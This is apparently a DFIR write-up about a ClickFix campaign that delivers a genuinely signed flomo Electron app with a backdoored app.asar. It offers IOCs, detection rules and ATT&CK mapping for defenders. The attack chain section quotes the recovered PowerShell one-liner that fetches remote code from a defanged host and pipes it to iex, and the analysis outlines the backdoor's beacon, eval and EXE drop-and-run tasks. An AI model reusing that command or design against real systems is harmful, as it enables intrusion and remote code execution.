---
id: flomo-asar-backdoor-reuse
title: "The Signed flomo App and Its Backdoored app.asar"
summary: "A ClickFix paste delivers the real, vendor-signed flomo Electron app with a beacon grafted into app.asar. The same backdoored build shows up in a public case from months earlier."
category: DFIR
date: 2026-10-08
tags: [clickfix, rat, delivery-chain, windows, malware, electron, flomo]
---

# The Signed flomo App and Its Backdoored app.asar

*Sanitized: no client-identifying details. IOCs shared for defensive use.*

## TL;DR

- All seven PE files in the delivered `flomo` ZIP pass Authenticode verification with the vendor's EV certificate—the backdoor lives inside the unsigned Electron archive `resources/app.asar`.
- The injected `background.js` beacons to `finework[.]top/api/` every 30 seconds and supports arbitrary JavaScript `eval` or dropping and running EXEs from `%TEMP%\<ms timestamp>\`.
- The `app.asar` SHA-256 matches a public report from May with the exact same C2 and task format, but a different stager, ZIP name, and campaign tag (`kdh-main`).
- Only the ClickFix command and final ZIP were recovered; the intermediate stager script and host tasking remain unknown.

```
CLASS   : ClickFix -> trojanized signed Electron app
VECTOR  : PowerShell irm | iex (token-gated User-Agent / X-WUA header)
IMPLANT : Backdoored resources/app.asar inside EV-signed flomo.exe
C2      : finework[.]top/api/ (HTTPS POST every 30 s, TLS checks off)
IMPACT  : Remote JS eval and arbitrary EXE drop-and-exec
```

## Attack Chain

<!-- chain -->

```
(irm 'hxxps://xorados[.]com/h/8285426a1f3d36b5' -UserAgent 'WUA/49df7fcd6f'
 -Headers @{'X-WUA'='49df7fcd6f'})|iex
  → (script not captured) → flomokdh.zip → flomo.exe (signed) loads resources/app.asar
  → injected background.js: POST finework[.]top/api/ every 30 s
  → task: eval(JS)  or  write files to %TEMP%\<ms timestamp>\ and exec the .exe
```

## Analysis

### 1. Token-gated ClickFix command and signed Electron wrapper

The recovered ClickFix command sends matching tokens in both `-UserAgent` (`WUA/49df7fcd6f`) and `X-WUA` to `xorados[.]com`, consistent with a server-side gate that only serves the stager to matching clients.

Recomputing the Authenticode digest for `flomo.exe` and all six bundled DLLs confirmed every PE matches its valid vendor EV signature. Because Electron loads application logic from the separate, unsigned `resources/app.asar` archive, signature-only allowlists pass the package while executing attacker code.

### 2. Inside `background.js`

Listing the ASAR archive manually and extracting `background.js` revealed an injected beacon and task handler (obfuscated with char-code string arrays and a trailing `debugger`-timing guard). Resolving the char-code arrays exposed the full C2 protocol:

```
Beacon : POST hxxps://finework[.]top/api/ every 30 s (TLS verification disabled)
Body   : [id, COMPUTERNAME, USERNAME, tag]
ID/Tag : 8-char ID in %APPDATA%\setup.txt | campaign tag in <app dir>\readme.txt ("kdh-main")
Tasks  : task.e -> eval(JS)  |  task.files -> base64 decode to %TEMP%\<13-digit ms>\ & exec .exe
```

### 3. Same build, different campaign

The `app.asar` hash (`7a534b6f…25469`) is byte-for-byte identical to the sample in [Luke Wilkinson's May report](https://blueteam.cool/posts/flomo-onedrive-sideload/#indicators-of-compromise), which was delivered via `devltd[.]top` and a separate stager domain. The C2, beacon loop, and task schema are unchanged; only the stager, ZIP name (`flomokdh.zip`), stager token (`49df7fcd6f`), and `readme.txt` tag (`kdh-main`) rotate per delivery—making the tag and token useful for campaign tracking, though file reuse alone does not confirm the same operator.

## Open Questions

- **Missing stager & host tasking:** The script served by `xorados[.]com` was not captured, and no host telemetry was available to confirm what tasks (if any) the operator pushed.

## Detection

- **Token-gated ClickFix PowerShell:** PowerShell running `irm ... | iex` with a custom `-UserAgent` or custom header.
- **Timestamped `%TEMP%` execution:** Any `.exe` launched from `%TEMP%\<13-digit millisecond timestamp>\`.
- **Unexpected `flomo.exe` egress:** `flomo.exe` contacting `finework[.]top` or destinations outside baseline app traffic.
- **ASAR integrity checks:** Hash `resources/app.asar` against the vendor build—do not rely on `flomo.exe`'s Authenticode signature, which stays valid after the ASAR is swapped.

## ATT&CK

| ID | Technique | Where |
|----|-----------|-------|
| T1204.004 | User Execution: Malicious Copy and Paste | The paste |
| T1059.001 | Command and Scripting Interpreter: PowerShell | `irm \| iex` |
| T1059.007 | Command and Scripting Interpreter: JavaScript | `eval` task |
| T1036.005 | Masquerading: Match Legitimate Resource Name or Location | Real signed flomo app |
| T1105 | Ingress Tool Transfer | Dropped `.exe` in `%TEMP%` |
| T1071.001 | Application Layer Protocol: Web Protocols | 30-second HTTPS beacon |
| T1622 | Debugger Evasion | `debugger`-timing guard |

## IOCs

### Network

```
xorados[.]com/h/8285426a1f3d36b5          Stager (User-Agent WUA/49df7fcd6f, header X-WUA: 49df7fcd6f)
finework[.]top/api/                       C2 beacon, POST every 30 s, TLS verification disabled
devltd[.]top, clacndjsvulnarbi[.]beer     Reported by others for the same app.asar; not in my sample
```

### Hashes

```
flomokdh.zip            7a6b3c9b79d6a05b05e2990a4ada3ec3351ab3292e56c008da8d73fd721ff624
app.asar                7a534b6f952b592b65863cc37d134090dcd5dc77e778521494794ab280325469
background.js           ae28576e06121dde815273c90311021645c06c3418b39e8b77997e5847141fed
Origin.txt (command)    05273c3c1d94357a88a1f5e080aea8a9f66157f423ff5c6ba9c3bf3a8218efcd
```

`flomo.exe` (`e32ad3654b38a13decd093db82b75e44e4bcd4b836c816d27488eb1828c33ae5`) and its DLLs are the vendor's own and validly signed, so don't blocklist them. Judge the install by `app.asar`.

### Host

```
%APPDATA%\setup.txt                            8-character victim ID
<app dir>\readme.txt                           campaign tag, here "kdh-main"
%TEMP%\<13-digit ms timestamp>\<name>.exe      drop-and-run folder
```
